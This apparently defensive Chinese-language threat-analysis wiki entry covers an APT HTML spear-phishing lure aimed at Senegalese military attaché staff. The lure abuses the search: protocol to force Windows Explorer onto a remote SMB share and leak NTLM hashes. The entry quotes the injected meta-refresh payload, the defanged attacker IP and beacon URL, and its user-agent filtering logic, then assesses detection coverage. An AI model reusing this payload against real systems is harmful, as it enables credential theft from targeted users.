---
title: "[sample] APT_SearchURI_SenegalMil_0336851d（2026-10-04 军政武官Nextcloud诱饵HTML滥用search协议重定向公网SMB）"
category: APT攻击
platform: Web/Windows
family: APT-SearchURISMB
sha256: 0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278
first_seen: 2026-10-04
parent_event: "[[[APT] 外交与军政主题HTML滥用search协议重定向远程SMB共享窃密与诱点执行链]]"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\0336851d92948169\0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.html"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.zip"
attack_surface: ["browser_search_uri_smuggling", "remote_smb_ntlm_leak_and_explorer_lure"]
coercion_mechanisms: ["military_attache_nextcloud_lure", "browser_switch_coercion_chrome_edge", "delayed_20s_fallback_decoy"]
evasion_techniques: ["ua_environment_filtering_block_mac_mobile_ff", "dynamic_meta_refresh_search_uri", "unique_target_beacon_tracking_id"]
solvable_layers: ["page-tagger", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, APT攻击, APT-SearchURISMB]
created: 2026-12-06
updated: 2026-12-06
---

# [sample] APT_SearchURI_SenegalMil_0336851d（2026-10-04 军政武官Nextcloud诱饵HTML滥用search协议重定向公网SMB）

> **一句话核心结论**：2026-10-04 针对塞内加尔武装部队及军备武官人员的定向 HTML 鱼叉附件，伪装 Nextcloud 共享文档，先发跟踪信标并按 UA 屏蔽移动/macOS/Firefox，仅对 Windows Chrome/Edge 动态注入 `<meta refresh>` 调用 `search:` 协议强制资源管理器打开公网 SMB 路径 `\\152[.]239[.]119[.]35\time\<id>`。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| SHA-256 | `0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278` |
| 威胁家族 / 平台 | **APT-SearchURISMB** / Web/Windows |
| 捕获日期（MalwareBazaar） | `2026-10-04` |
| 归属主线 / 挂接母页 | APT攻击 / [[[APT] 外交与军政主题HTML滥用search协议重定向远程SMB共享窃密与诱点执行链]] |
| 原始样本名 / 体积 | `Contact Information Regarding Cooperation Armaments and Military Attache Matters.html` / `35,214` 字节 |
| 本地样本实体路径 | [0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.html](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/0336851d92948169/0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.html) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\0336851d92948169\0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.html`) |
| 本地加密归档包（密码 `infected`） | [0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.zip`) |

## 2. 实测逆向证据与攻击手法剖析

- **高度定制化军政诱饵**：文件名与标题为 `Contact Information Regarding Cooperation, Armaments and Military Attache Matters`，正文内含塞内加尔军队总参谋部（`Etat major général des Armées, Camp Dial Diop`）真实机构通信录片段，外层套用高仿 Nextcloud 蓝白共享卡片。
- **定向信标与精准环境过滤**：页面加载即向 `hxxp://152[.]239[.]119[.]35/thyrs/jgalqwgipoqbg.php?id=3dc2181c...` 发起唯一目标 ID 回传；随后正则校验 `navigator.userAgent`，若为 Mobile/Android/iOS/macOS 或 Firefox 则展示 `#alertBox` 提示 `"Access is only available from a web browser Chrome or Microsoft Edge"` 诱导受害者切换至易受 `search:` 协议利用的 Windows 浏览器环境。
- **动态协议重定向与 20 秒延迟掩护**：命中 Windows Chrome/Edge 时动态插入 `<meta http-equiv="refresh" content="0; url=search:query=sharedDocument&crumb=location:\\152[.]239[.]119[.]35\time\<64位目标ID>&displayname=sharedDocument">`，强制唤起本地 Explorer 连接攻击者 SMB 共享（泄露 NTLMv2 并展示伪装文档夹 `sharedDocument`），同时延迟 20 秒显示备用说明降低怀疑。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `page-tagger` | 离线/异常 HTML 内含动态注入 `search:` 指向公网 IP UNC 路径 + 强制切换 Chrome/Edge 环境检测逻辑 | **直接命中** |
| `HSDR` | 拦截浏览器触发 `search:`/`search-ms:` 外部协议指向非内网公网 IP 的 SMB 握手与 Explorer 拉起 | **直接命中** |
| `3B-Agent` | 识别军政共享文档页无理由屏蔽 Firefox/Mac 并强制拉起本地搜索协议的高危 APT 诱骗特征 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`browser_search_uri_smuggling`, `remote_smb_ntlm_leak_and_explorer_lure`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`military_attache_nextcloud_lure`, `browser_switch_coercion_chrome_edge`, `delayed_20s_fallback_decoy`
- **对抗规避手法（`evasion_techniques`）**：`ua_environment_filtering_block_mac_mobile_ff`, `dynamic_meta_refresh_search_uri`, `unique_target_beacon_tracking_id`
- **可解决分层（`solvable_layers`）**：`page-tagger`, `HSDR`, `3B-Agent`
